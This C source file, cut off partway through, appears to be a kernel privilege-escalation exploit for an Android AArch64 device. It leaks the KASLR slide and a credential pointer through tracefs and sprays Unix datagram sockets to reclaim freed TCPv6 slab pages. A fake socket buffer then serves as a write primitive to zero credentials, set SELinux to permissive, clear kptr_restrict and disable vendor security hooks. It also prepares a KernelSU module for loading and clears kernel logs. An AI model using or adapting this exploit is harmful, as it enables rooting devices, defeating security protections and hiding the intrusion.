// xprobe2.c - R48: order-3 UDS dgram reclaim of freed TCPv6 slab pages (143466)
//   leak : tracefs leak of KASLR slide + current cred (prepare_creds alloc)
//   r3   : create triggers, close parents, wait slab free, spray 48000B UDS
//   dgrams
//          (order-3 frag page) and match mm_page_alloc order=3 pfn against slab
//          bases. Also validates re-spray (recv+send) returns the same page.
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef IPV6_ADDRFORM
#define IPV6_ADDRFORM 1
#endif
#ifndef F_SETPIPE_SZ
#define F_SETPIPE_SZ 1031
#endif
#ifndef F_GETPIPE_SZ
#define F_GETPIPE_SZ 1032
#endif
#ifndef MADV_NOHUGEPAGE
#define MADV_NOHUGEPAGE 15
#endif

#define TR "/sys/kernel/tracing"
#define MAXBUF (48u << 20)
#define TCPV6_REQ 2720ULL
#define TCPV6_ALLOC 2752ULL
#define CRED_SITE_LINK 0xffffffc0080e998cULL
#define CRED_SITE_LOW21 (CRED_SITE_LINK & 0x1fffffULL)
#define LIN_BASE 0xffffff7fc0000000ULL

/* 48000B UDS dgram: head 15232B (order-2, 15616B) + order-3 frag page 32768B */
#define UDS_LEN 48000
#define FRAG_OFF 15232

#define TCPV6_OBJ 2752ULL
#define TCPV6_PER_SLAB 11
#define TCPV6_SLAB_MASK (~0x7fffULL)
#define OFF_TCP6_PINFO 0xa08

/* fake-skb write primitive (sock_rmem_free: atomic_sub(truesize, sk+0xf0)) */
#define SOCK_RMEM_FREE_LINK 0xffffffc008dcfab0ULL
#define PAGE_LEN 32768U
#define FAKE_OFF 0U

/* vr.ko sys_exit killer neutralization (static kallsyms_6172 addresses).
 * __tracepoint_sys_exit.funcs is at struct tracepoint +0x40.  The vr handler
 * entry has KCFI type 0x4877830c and starts with stp/mov (qword below).
 * Redirect its func pointer (low 32 bits, same high 32 bits as kernel text)
 * to the built-in rsc_syscall_exit_hook, which has the same KCFI type and
 * never dereferences the tracepoint data pointer. */
#define TP_SYS_EXIT_STATIC 0xffffffc00a3252c0ULL
#define TP_SYS_EXIT_FUNCS_OFF 0x40ULL
#define TP_FUNC_STRIDE 0x18ULL
#define RSC_SYSCALL_EXIT_HOOK_STATIC 0xffffffc0082e1f7cULL
#define VR_EXIT_HANDLER_QWORD 0x910003fda9bf7bfdULL

static int g_cpu = 2;
static int g_me;
static int g_x6 = 0;
static int g_skipkp = 0; /* nokp: skip ph-lo/ph-hi writes (kprobe pre_handler
                            already zeroed on this boot) */

static volatile int g_stage;
static void on_alrm(int sig) {
  char b[96];
  int n;
  (void)sig;
  n = snprintf(b, sizeof(b), "\n[x6] ALARM stage=%d\n", g_stage);
  write(2, b, (size_t)n);
  alarm(5);
}

static uint16_t u16(const unsigned char *b, size_t o);
static uint32_t u32(const unsigned char *b, size_t o);
static uint64_t u64(const unsigned char *b, size_t o);

static void put32(unsigned char *p, size_t o, uint32_t v) {
  memcpy(p + o, &v, 4);
}
static void put64(unsigned char *p, size_t o, uint64_t v) {
  memcpy(p + o, &v, 8);
}

#define KO_BASE_SLIDE 0x1baea00000ULL
#define KO_STATIC_MIN 0xffffffc000000000ULL
#define KO_STATIC_MAX 0xffffffc010000000ULL
#define KO_EXPECT_ADDR_ABS 262
#define KO_BASE_PATH "/data/local/tmp/kernelsu-base-6172.ko"
#define KO_LIVE_PATH "/data/local/tmp/kernelsu-live-6172.ko"

static int rebind_ko(const char *src, const char *dst, uint64_t new_slide) {
  int in = -1, out = -1, rc = -1;
  unsigned char *d = NULL;
  off_t sz;
  uint64_t shoff;
  uint16_t shentsize, shnum;
  int found = 0, count = 0;
  if (!src || !dst || (new_slide & 0x1fffffULL) ||
      new_slide > 0x3f00000000ULL) {
    fprintf(stderr, "[rebind] invalid slide/args slide=%#llx\n",
            (unsigned long long)new_slide);
    return -1;
  }
  in = open(src, O_RDONLY | O_CLOEXEC);
  if (in < 0) {
    fprintf(stderr, "[rebind] open %s failed: %s\n", src, strerror(errno));
    goto done;
  }
  sz = lseek(in, 0, SEEK_END);
  if (sz <= 64 || sz > (16 << 20)) {
    fprintf(stderr, "[rebind] bad size %lld\n", (long long)sz);
    goto done;
  }
  if (lseek(in, 0, SEEK_SET) != 0) {
    fprintf(stderr, "[rebind] seek failed: %s\n", strerror(errno));
    goto done;
  }
  d = malloc((size_t)sz);
  if (!d) {
    fprintf(stderr, "[rebind] malloc failed\n");
    goto done;
  }
  {
    size_t got = 0;
    while (got < (size_t)sz) {
      ssize_t r = read(in, d + got, (size_t)sz - got);
      if (r <= 0) {
        fprintf(stderr, "[rebind] read failed errno=%d\n", errno);
        goto done;
      }
      got += (size_t)r;
    }
  }
  if (u32(d, 0) != 0x464c457fU || d[4] != 2 || u16(d, 18) != 183) {
    fprintf(stderr, "[rebind] not an ELF64 AArch64 file\n");
    goto done;
  }
  shoff = u64(d, 0x28);
  shentsize = u16(d, 0x3a);
  shnum = u16(d, 0x3c);
  if (shentsize != 64 || shnum == 0 || shoff > (uint64_t)sz ||
      shoff + (uint64_t)shnum * 64ULL > (uint64_t)sz) {
    fprintf(stderr, "[rebind] bad section table\n");
    goto done;
  }
  for (uint16_t i = 0; i < shnum; i++) {
    size_t so = (size_t)shoff + (size_t)i * 64;
    uint32_t typ = u32(d, so + 4);
    uint64_t soff, ssize, entsize;
    if (typ != 2) continue; /* SHT_SYMTAB */
    found = 1;
    soff = u64(d, so + 0x18);
    ssize = u64(d, so + 0x20);
    entsize = u64(d, so + 0x38);
    if (entsize != 24 || soff > (uint64_t)sz ||
        ssize > (uint64_t)sz - soff || (ssize % entsize) != 0) {
      fprintf(stderr, "[rebind] bad symtab\n");
      goto done;
    }
    for (uint64_t j = 0; j < ssize / entsize; j++) {
      size_t e = (size_t)soff + (size_t)j * 24;
      uint16_t shndx = u16(d, e + 6);
      uint64_t val = u64(d, e + 8);
      uint64_t stat, nv;
      if (shndx != 0xfff1 || val < 0xffffffc000000000ULL) continue;
      stat = val - KO_BASE_SLIDE;
      if (stat < KO_STATIC_MIN || stat >= KO_STATIC_MAX) {
        fprintf(stderr,
                "[rebind] unexpected ABS value %#llx (old slide mismatch?)\n",
                (unsigned long long)val);
        goto done;
      }
      nv = stat + new_slide;
      if (nv < stat) {
        fprintf(stderr, "[rebind] overflow %#llx\n", (unsigned long long)stat);
        goto done;
      }
      put64(d, e + 8, nv);
      count++;
    }
  }
  if (!found || count != KO_EXPECT_ADDR_ABS) {
    fprintf(stderr, "[rebind] bad symbol count found=%d addr_abs=%d expected=%d\n",
            found, count, KO_EXPECT_ADDR_ABS);
    goto done;
  }
  out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
  if (out < 0) {
    fprintf(stderr, "[rebind] open %s failed: %s\n", dst, strerror(errno));
    goto done;
  }
  {
    size_t put = 0;
    while (put < (size_t)sz) {
      ssize_t w = write(out, d + put, (size_t)sz - put);
      if (w <= 0) {
        fprintf(stderr, "[rebind] write failed errno=%d\n", errno);
        goto done;
      }
      put += (size_t)w;
    }
  }
  if (close(out) != 0) {
    out = -1;
    fprintf(stderr, "[rebind] close failed errno=%d\n", errno);
    goto done;
  }
  out = -1;
  rc = 0;
  printf("[rebind] symbols=%d old_slide=%#llx new_slide=%#llx size=%lld -> %s\n",
         count, (unsigned long long)KO_BASE_SLIDE,
         (unsigned long long)new_slide, (long long)sz, dst);
done:
  if (out >= 0) close(out);
  if (in >= 0) close(in);
  free(d);
  return rc;
}

static void build_write_page(unsigned char *page, uint64_t P, uint64_t slide,
                             uint64_t target, uint32_t amt) {
  size_t j;
  memset(page, 0, PAGE_LEN);
  put64(page, 24, target - 0xf0ULL);            /* skb->sk              */
  put64(page, 96, SOCK_RMEM_FREE_LINK + slide); /* skb->destructor      */
  put32(page, 232, amt);                        /* skb->truesize        */
  put32(page, 236, 1);                          /* skb->users           */
  page[126] = 0x04;                             /* fclone = ORIG (bits 3:2) */
  put32(page, 496, 2);                          /* fclone_ref           */
  for (j = 0; j < TCPV6_PER_SLAB; j++) {
    size_t np = j * TCPV6_OBJ + OFF_TCP6_PINFO;
    put64(page, np + 0x78, P + FAKE_OFF); /* np->pktoptions        */
  }
}

static int read_status_uids(unsigned *v4) {
  FILE *f = fopen("/proc/self/status", "r");
  char line[256];
  int got = 0, any = 0;
  if (!f)
    return -1;
  while (fgets(line, sizeof(line), f)) {
    if (!strncmp(line, "Uid:", 4)) {
      got = sscanf(line + 4, "%u %u %u %u", &v4[0], &v4[1], &v4[2], &v4[3]);
      any = 1;
      break;
    }
  }
  fclose(f);
  return (any && got == 4) ? 0 : -1;
}

static int read_status_gids(unsigned *v4) {
  FILE *f = fopen("/proc/self/status", "r");
  char line[256];
  int got = 0, any = 0;
  if (!f)
    return -1;
  while (fgets(line, sizeof(line), f)) {
    if (!strncmp(line, "Gid:", 4)) {
      got = sscanf(line + 4, "%u %u %u %u", &v4[0], &v4[1], &v4[2], &v4[3]);
      any = 1;
      break;
    }
  }
  fclose(f);
  return (any && got == 4) ? 0 : -1;
}

static int read_status_cap(const char *key, uint64_t *out) {
  FILE *f = fopen("/proc/self/status", "r");
  char line[256];
  int got = -1;
  if (!f)
    return -1;
  while (fgets(line, sizeof(line), f)) {
    if (!strncmp(line, key, strlen(key))) {
      unsigned long long x = 0;
      if (sscanf(line + strlen(key), " %llx", &x) == 1)
        got = 0;
      *out = x;
      break;
    }
  }
  fclose(f);
  return got;
}

static int check_write_result(int kind, int idx) {
  unsigned v4[4];
  uint64_t cap = 0;
  if (kind == 0) {
    if (read_status_uids(v4))
      return -1;
    return v4[idx] == 0;
  }
  if (kind == 1) {
    if (read_status_gids(v4))
      return -1;
    return v4[idx] == 0;
  }
  if (kind == 3) {
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    char c[16] = {0};
    int v = -1;
    if (f) {
      if (fgets(c, sizeof(c), f))
        v = atoi(c);
      fclose(f);
    }
    return v == 0;
  }
  if (kind == 4) {
    FILE *f = fopen("/proc/sys/kernel/kptr_restrict", "r");
    char c[16] = {0};
    int v = -1;
    if (f) {
      if (fgets(c, sizeof(c), f))
        v = atoi(c);
      fclose(f);
    }
    return v == 0;
  }
  if (read_status_cap(idx < 2 ? "CapPrm:" : "CapEff:", &cap))
    return -1;
  if ((idx & 1) == 0)
    return (uint32_t)cap == 0xffffffffu;
  return cap == 0xffffffffffffffffULL;
}

/* ---- perf IP sampling: locate hooks_defend module .text after escalation ----
 */
static uint64_t now_ns(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}
static uint64_t perf_bsp_leak(uint64_t slide) {
  struct perf_event_attr pa;
  const int npages = 16, pg = 4096;
  size_t mlen = (size_t)(1 + npages) * pg;
  unsigned char *mb;
  struct perf_event_mmap_page *meta;
  unsigned char *data;
  uint64_t tail = 0, end;
  uint64_t rt_stext = 0xffffffc008000000ULL + slide;
  uint64_t mod_lo = rt_stext - 0x8000000ULL;
  unsigned long long nmod = 0, nkern = 0, nother = 0;
  unsigned long long mods[256];
  unsigned int modc[256];
  int nmods = 0, i, fd;
  unsigned long long ker[16], kerc[16];
  int nker = 0;
  memset(mods, 0, sizeof(mods));
  memset(modc, 0, sizeof(modc));
  memset(ker, 0, sizeof(ker));
  memset(kerc, 0, sizeof(kerc));
  memset(&pa, 0, sizeof(pa));
  pa.type = PERF_TYPE_SOFTWARE;
  pa.size = sizeof(pa);
  pa.config = PERF_COUNT_SW_CPU_CLOCK;
  pa.sample_period = 1000;
  pa.sample_type = PERF_SAMPLE_IP;
  pa.exclude_user = 1;
  pa.exclude_hv = 1;
  pa.wakeup_events = 1;
  fd = (int)syscall(__NR_perf_event_open, &pa, 0, -1, -1, 0);
  if (fd < 0) {
    printf("[p] perf open fail errno=%d\n", errno);
    return 0;
  }
  mb = mmap(NULL, mlen, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (mb == MAP_FAILED) {
    printf("[p] perf mmap fail errno=%d\n", errno);
    close(fd);
    return 0;
  }
  meta = (struct perf_event_mmap_page *)mb;
  data = mb + pg;
  printf("[p] window mod=[%#llx,%#llx) stext=%#llx\n",
         (unsigned long long)mod_lo, (unsigned long long)rt_stext,
         (unsigned long long)rt_stext);
  end = now_ns() + 2ULL * 1000000000ULL;
  while (now_ns() < end) {
    char b[128];
    int f = open("/sys/kernel/bsp_security/def_on", O_RDONLY | O_CLOEXEC);
    if (f >= 0) {
      read(f, b, sizeof(b));
      close(f);
    }
    f = open("/sys/kernel/bsp_security/kptr_dfd_on", O_RDONLY | O_CLOEXEC);
    if (f >= 0) {
      read(f, b, sizeof(b));
      close(f);
    }
    f = open("/sys/kernel/bsp_security/khs_num", O_RDONLY | O_CLOEXEC);
    if (f >= 0) {
      read(f, b, sizeof(b));
      close(f);
    }
    {
      uint64_t head = __atomic_load_n(&meta->data_head, __ATOMIC_ACQUIRE);
      while (tail < head) {
        uint64_t off = tail % ((uint64_t)npages * pg);
        uint32_t rtype;
        uint16_t rsize;
        uint64_t ip;
        if (off + 8 > (uint64_t)npages * pg)
          break;
        memcpy(&rtype, data + off, 4);
        memcpy(&rsize, data + off + 6, 2);
        if (rtype == PERF_RECORD_SAMPLE && rsize >= 16) {
          memcpy(&ip, data + off + 8, 8);
          if (ip >= mod_lo && ip < rt_stext) {
            int seen = -1;
            nmod++;
            for (i = 0; i < nmods; i++)
              if (mods[i] == ip) {
                seen = i;
                break;
              }
            if (seen >= 0)
              modc[seen]++;
            else if (nmods < 256) {
              mods[nmods] = ip;
              modc[nmods] = 1;
              nmods++;
            }
          } else if (ip >= rt_stext) {
            int found = 0;
            nkern++;
            for (i = 0; i < nker; i++)
              if (ker[i] == ip) {
                kerc[i]++;
                found = 1;
                break;
              }
            if (!found && nker < 16) {
              ker[nker] = ip;
              kerc[nker] = 1;
              nker++;
            }
          } else {
            nother++;
          }
        }
        if (rsize == 0)
          break;
        tail += rsize;
      }
      meta->data_tail = tail;
    }
  }
  printf("[p] samples mod=%llu kern=%llu other=%llu uniqmod=%d\n", nmod, nkern,
         nother, nmods);
  for (i = 0; i < nmods; i++)
    printf("[p] MODIP %#llx cnt=%u off_from_stext=-%#llx\n", mods[i], modc[i],
           (unsigned long long)(rt_stext - mods[i]));
  for (i = 0; i < nker && i < 10; i++)
    printf("[p] KERIP %#llx cnt=%llu\n", ker[i], kerc[i]);
  munmap(mb, mlen);
  close(fd);
  /* find hooks_defend .text base: anchors are known .text function starts */
  {
    static const unsigned int anchors[] = {
        0x44,  0xa4,  0x44c,  0x494,  0x540,  0xc00, 0xc5c, 0xd68,
        0xe08, 0xfcc, 0x1064, 0x11d8, 0x1360, 0x1a8, 0x230, 0x1eb8};
    unsigned long long best = 0;
    int bestw = 0, ai;
    for (i = 0; i < nmods; i++) {
      if (modc[i] < 3)
        continue;
      for (ai = 0; ai < (int)(sizeof(anchors) / sizeof(anchors[0])); ai++) {
        unsigned long long b;
        int w = 0, k;
        if (mods[i] < (unsigned long long)anchors[ai])
          continue;
        b = mods[i] - anchors[ai];
        if (b & 0xfff)
          continue;
        for (k = 0; k < nmods; k++)
          if (mods[k] >= b && mods[k] < b + 0x3484ULL)
            w += (int)modc[k];
        if (w > bestw) {
          bestw = w;
          best = b;
        }
      }
    }
    printf("[p] TEXTBASE cand=%#llx weight=%d\n", best, bestw);
    return best;
  }
}
static void dump_cred_status(const char *tag) {
  unsigned u4[4] = {0}, g4[4] = {0};
  uint64_t prm = 0, eff = 0;
  read_status_uids(u4);
  read_status_gids(g4);
  read_status_cap("CapPrm:", &prm);
  read_status_cap("CapEff:", &eff);
  printf("[x6] %s uid=%u,%u,%u,%u gid=%u,%u,%u,%u capPrm=%#llx capEff=%#llx\n",
         tag, u4[0], u4[1], u4[2], u4[3], g4[0], g4[1], g4[2], g4[3],
         (unsigned long long)prm, (unsigned long long)eff);
}

static void dump_kmsg_clear(void) {
  syscall(116 /* __NR_syslog */, 5 /* SYSLOG_ACTION_CLEAR */, NULL, 0);
}

static void dump_kmsg_show(const char *tag) {
  static char kb[1 << 20];
  errno = 0;
  int n = (int)syscall(116, 3 /* SYSLOG_ACTION_READ_ALL */, kb, sizeof(kb) - 1);
  if (n > 0) {
    kb[n] = 0;
    printf("[kmsg %s] len=%d\n%s\n", tag, n, kb);
  } else {
    printf("[kmsg %s] n=%d errno=%d\n", tag, n, errno);
  }
}

static int find_proc_pids(const char *needle, int *out, int max) {
  DIR *d = opendir("/proc");
  struct dirent *de;
  int n = 0;
  if (!d)
    return 0;
  while ((de = readdir(d)) && n < max) {
    char path[64], b[512];
    int fd, r, i;
    if (de->d_name[0] < '0' || de->d_name[0] > '9')
      continue;
    snprintf(path, sizeof(path), "/proc/%s/cmdline", de->d_name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
      continue;
    r = (int)read(fd, b, sizeof(b) - 1);
    close(fd);
    if (r <= 0)
      continue;
    b[r] = 0;
    for (i = 0; i < r - 1; i++)
      if (b[i] == 0)
        b[i] = ' ';
    if (strstr(b, needle))
      out[n++] = atoi(de->d_name);
  }
  closedir(d);
  return n;
}

static void sig_named(const char *needle, int sig, const char *tag) {
  int pids[32], n = find_proc_pids(needle, pids, 32), i;
  for (i = 0; i < n; i++) {
    int r = kill(pids[i], sig);
    printf("[x6] %s pid=%d sig=%d ret=%d errno=%d\n", tag, pids[i], sig, r,
           errno);
  }
  if (n == 0)
    printf("[x6] %s none\n", tag);
}

/* returns count of order-3 mm_page_alloc events by this pid; last pfn in *out
 */
static int last_order3_pfn(const unsigned char *b, long n, uint64_t *out) {
  int k, cnt = 0;
  for (k = 8; k + 32 <= n; k += 4) {
    uint64_t pfn;
    uint32_t order;
    if (u32(b, k - 4) != (uint32_t)g_me)
      continue;
    pfn = u64(b, k);
    order = u32(b, k + 8);
    if (pfn >= (1ULL << 26) || order > 4)
      continue;
    if (order == 3) {
      *out = pfn;
      cnt++;
    }
  }
  return cnt;
}

static uint64_t now_ms(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (uint64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void pin(int cpu) {
  cpu_set_t set;
  CPU_ZERO(&set);
  CPU_SET(cpu, &set);
  if (sched_setaffinity(0, sizeof(set), &set))
    fprintf(stderr, "[!] sched_setaffinity(%d): %s\n", cpu, strerror(errno));
}

static int wr(const char *p, const char *s) {
  int fd = open(p, O_WRONLY | O_CLOEXEC);
  int r, e;
  if (fd < 0)
    return -errno;
  r = (int)write(fd, s, strlen(s));
  e = errno;
  close(fd);
  return r < 0 ? -e : 0;
}

static uint16_t u16(const unsigned char *b, size_t o) {
  uint16_t v;
  memcpy(&v, b + o, 2);
  return v;
}
static uint32_t u32(const unsigned char *b, size_t o) {
  uint32_t v;
  memcpy(&v, b + o, 4);
  return v;
}
static uint64_t u64(const unsigned char *b, size_t o) {
  uint64_t v;
  memcpy(&v, b + o, 8);
  return v;
}
static int is_kptr(uint64_t v) { return (v >> 48) == 0xffffULL; }

static void drain_cpu(int cpu) {
  unsigned char tmp[65536];
  char path[128];
  int fd;
  snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
  fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
  if (fd < 0)
    return;
  while (read(fd, tmp, sizeof(tmp)) > 0)
    ;
  close(fd);
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap) {
  char path[128];
  size_t tot = 0;
  int fd;
  snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
  fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
  if (fd < 0) {
    fprintf(stderr, "[!] open %s: %s\n", path, strerror(errno));
    return -1;
  }
  while (tot < cap) {
    ssize_t r = read(fd, buf + tot, cap - tot);
    if (r <= 0)
      break;
    tot += (size_t)r;
  }
  close(fd);
  return (long)tot;
}

static void trace_begin(void) {
  wr(TR "/tracing_on", "0");
  wr(TR "/trace", "\n");
  drain_cpu(g_cpu);
  wr(TR "/tracing_on", "1");
}
static void trace_end(void) { wr(TR "/tracing_on", "0"); }

static void setup_events(void) {
  static const char *evs[] = {
      "kmem_cache_alloc", "kmalloc",      "kmem_cache_free",
      "mm_page_alloc",    "mm_page_free",
  };
  char line[128];
  unsigned i;
  for (i = 0; i < sizeof(evs) / sizeof(evs[0]); i++) {
    snprintf(line, sizeof(line), "!enable_event:kmem:%s\n", evs[i]);
    wr(TR "/events/kmem/rss_stat/trigger", line);
  }
  for (i = 0; i < sizeof(evs) / sizeof(evs[0]); i++) {
    snprintf(line, sizeof(line), "enable_event:kmem:%s\n", evs[i]);
    int r = wr(TR "/events/kmem/rss_stat/trigger", line);
    if (r)
      fprintf(stderr, "[!] enable %s: %s\n", evs[i], strerror(-r));
  }
}

static void ev_disable_all(void) {
  static const char *evs[] = {
      "kmem_cache_alloc", "kmalloc",      "kmem_cache_free",
      "mm_page_alloc",    "mm_page_free",
  };
  char line[128];
  unsigned i;
  for (i = 0; i < sizeof(evs) / sizeof(evs[0]); i++) {
    snprintf(line, sizeof(line), "!enable_event:kmem:%s\n", evs[i]);
    wr(TR "/events/kmem/rss_stat/trigger", line);
  }
}
static void ev_enable(const char *name) {
  char line[128];
  int r;
  snprintf(line, sizeof(line), "enable_event:kmem:%s\n", name);
  r = wr(TR "/events/kmem/rss_stat/trigger", line);
  if (r)
    fprintf(stderr, "[!] enable %s: %s\n", name, strerror(-r));
}

struct kalloc_rec {
  uint64_t site, ptr, req, alloc;
};

static int scan_kalloc(const unsigned char *b, size_t n, int pid,
                       struct kalloc_rec *out, int max) {
  int cnt = 0;
  size_t i;
  for (i = 8; i + 32 <= n; i += 4) {
    uint64_t site, ptr, req, alloc;
    if (u32(b, i - 4) != (uint32_t)pid)
      continue;
    site = u64(b, i);
    ptr = u64(b, i + 8);
    req = u64(b, i + 16);
    alloc = u64(b, i + 24);
    if (!is_kptr(site) || !is_kptr(ptr))
      continue;
    if (req == 0 || req > (1ULL << 25) || alloc == 0 || alloc > (1ULL << 25))
      continue;
    if (cnt < max) {
      out[cnt].site = site;
      out[cnt].ptr = ptr;
      out[cnt].req = req;
      out[cnt].alloc = alloc;
    }
    cnt++;
  }
  return cnt;
}

static int do_leak(uint64_t *slide_out, uint64_t *cred_out) {
  unsigned char *buf = malloc(MAXBUF);
  struct kalloc_rec *ka = calloc(4096, sizeof(*ka));
  int n_ka, i, found = 0;
  uint64_t site_f = 0, ptr_f = 0;
  long n;
  uid_t ruid, euid, suid;

  if (!buf || !ka)
    return -1;
  if (getresuid(&ruid, &euid, &suid) != 0)
    return -1;
  printf("[leak] uid=%d euid=%d pid=%d cpu=%d\n", ruid, euid, g_me, g_cpu);
  trace_begin();
  errno = 0;
  {
    int rc = (int)syscall(SYS_setuid, ruid);
    printf("[leak] setuid(%d) rc=%d errno=%d\n", ruid, rc, errno);
  }
  usleep(2000);
  trace_end();
  n = read_cpu(g_cpu, buf, MAXBUF);
  printf("[leak] raw=%ld\n", n);
  if (n <= 0) {
    free(buf);
    free(ka);
    return -1;
  }
  n_ka = scan_kalloc(buf, (size_t)n, g_me, ka, 4096);
  printf("[leak] kalloc_recs=%d\n", n_ka);
  for (i = 0; i < n_ka && i < 4096; i++) {
    if ((ka[i].site & 0x1fffffULL) == CRED_SITE_LOW21) {
      uint64_t slide = ka[i].site - CRED_SITE_LINK;
      printf("[leak] HIT site=%#llx ptr=%#llx req=%llu alloc=%llu slide=%#llx "
             "align2M=%d\n",
             (unsigned long long)ka[i].site, (unsigned long long)ka[i].ptr,
             (unsigned long long)ka[i].req, (unsigned long long)ka[i].alloc,
             (unsigned long long)slide, (int)((slide & 0x1fffff) == 0));
      if (!found) {
        found = 1;
        site_f = ka[i].site;
        ptr_f = ka[i].ptr;
      }
    }
  }
  if (found) {
    *slide_out = site_f - CRED_SITE_LINK;
    *cred_out = ptr_f;
  }
  free(buf);
  free(ka);
  return found ? 0 : -1;
}

static int make_trigger_port(uint16_t want_port, int *par, int *ch, int nch) {
  struct sockaddr_in6 addr6;
  struct sockaddr_in addr4;
  struct sockaddr unspec = {.sa_family = AF_UNSPEC};
  socklen_t len = sizeof(addr4);
  int one = 1, zero = 0;
  int lfd = -1, cfd = -1, sfd = -1, wfd = -1, k;
  uint16_t port;

  lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (lfd < 0)
    return -1;
  setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
  memset(&addr6, 0, sizeof(addr6));
  addr6.sin6_family = AF_INET6;
  addr6.sin6_addr = in6addr_any;
  addr6.sin6_port = htons(want_port);
  if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6)) || listen(lfd, 4))
    goto fail;
  {
    socklen_t al = sizeof(addr6);
    if (getsockname(lfd, (struct sockaddr *)&addr6, &al))
      goto fail;
    port = ntohs(addr6.sin6_port);
  }
  cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
  {
    struct in6_addr mapped;
    memset(&mapped, 0, sizeof(mapped));
    mapped.s6_addr16[5] = 0xffff;
    mapped.s6_addr32[3] = htonl(INADDR_LOOPBACK);
    addr6.sin6_addr = mapped;
  }
  if (cfd < 0 || connect(cfd, (struct sockaddr *)&addr6, sizeof(addr6)))
    goto fail;
  sfd = accept(lfd, NULL, NULL);
  if (sfd < 0)
    goto fail;
  close(lfd);
  lfd = -1;
  {
    int family = AF_INET;
    if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family, sizeof(family)))
      goto fail;
  }
  if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
      errno != EINVAL)
    goto fail;
  setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  if (getsockname(sfd, (struct sockaddr *)&addr4, &len))
    goto fail;
  port = ntohs(addr4.sin_port);
  memset(&addr4, 0, sizeof(addr4));
  addr4.sin_family = AF_INET;
  addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  addr4.sin_port = htons(port);
  if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4)) || listen(sfd, 4))
    goto fail;
  for (k = 0; k < nch; k++) {
    wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (wfd < 0 || connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4)))
      goto fail;
    ch[k] = accept(sfd, NULL, NULL);
    close(wfd);
    wfd = -1;
    if (ch[k] < 0)
      goto fail;
  }
  close(cfd);
  *par = sfd;
  return 0;
fail:
  fprintf(stderr, "[MK] fail errno=%d\n", errno);
  if (wfd >= 0)
    close(wfd);
  if (sfd >= 0)
    close(sfd);
  if (cfd >= 0)
    close(cfd);
  if (lfd >= 0)
    close(lfd);
  return -1;
}

static int slab_tcpv6(int *active, int *total, int *slabs) {
  FILE *f = fopen("/proc/slabinfo", "r");
  char line[512];
  int r = -1;
  if (!f)
    return -1;
  while (fgets(line, sizeof(line), f)) {
    if (!strncmp(line, "TCPv6 ", 6)) {
      int a = 0, t = 0, sz = 0, op = 0, pp = 0, sa = 0, st = 0;
      if (sscanf(line,
                 "TCPv6 %d %d %d %d %d : tunables %*d %*d %*d : slabdata %d %d "
                 "%*d",
                 &a, &t, &sz, &op, &pp, &sa, &st) == 7) {
        *active = a;
        *total = t;
        *slabs = st;
        r = 0;
      }
      break;
    }
  }
  fclose(f);
  return r;
}

static void show_slab(const char *tag) {
  FILE *f = fopen("/proc/slabinfo", "r");
  char line[512];
  while (f && fgets(line, sizeof(line), f)) {
    if (!strncmp(line, "TCPv6 ", 6) || !strncmp(line, "TCP ", 4) ||
        !strncmp(line, "cred_jar ", 9))
      printf("[slab:%s] %s", tag, line);
  }
  if (f)
    fclose(f);
}

#define MAXT 400
static int par[MAXT];
static int ch[MAXT][32];
struct pcp_ballast;

struct wctx {
  int (*sv)[2];
  unsigned char *pl;
  unsigned char *rb;
  unsigned char *buf;
  int hit_s;
  uint64_t hit_va, hit_pfn, slide;
  int t0;
  int *child_i;
  int *rc;
  struct pcp_ballast *pb;
};

static void pcp_x6_reset(struct pcp_ballast *b, int cpu, const char *tag);

static void rd_file(const char *path, const char *tag) {
  char b[256] = "";
  FILE *f = fopen(path, "r");
  if (f) {
    if (fgets(b, sizeof(b), f))
      printf("[x6] %s %s", tag, b);
    fclose(f);
  } else {
    printf("[x6] %s open errno=%d\n", tag, errno);
  }
}

static int do_wr(struct wctx *c, uint64_t target, uint32_t amt,
                 const char *name) {
  ssize_t rr;
  uint64_t opfn = 0;
  long n;
  int n3, cfd;
  pcp_x6_reset(c->pb, g_cpu, name);
  build_write_page(c->pl + FRAG_OFF, c->hit_va, c->slide, target, amt);
  trace_begin();
  rr = recv(c->sv[c->hit_s][0], c->rb, UDS_LEN, 0);
  trace_end();
  if (rr != (ssize_t)UDS_LEN) {
    printf("[x6] w %s recv fail r=%zd errno=%d\n", name, rr, errno);
    return -1;
  }
  trace_begin();
  rr = send(c->sv[c->hit_s][1], c->pl, UDS_LEN, 0);
  trace_end();
  if (rr != (ssize_t)UDS_LEN) {
    printf("[x6] w %s send fail r=%zd errno=%d\n", name, rr, errno);
    return -1;
  }
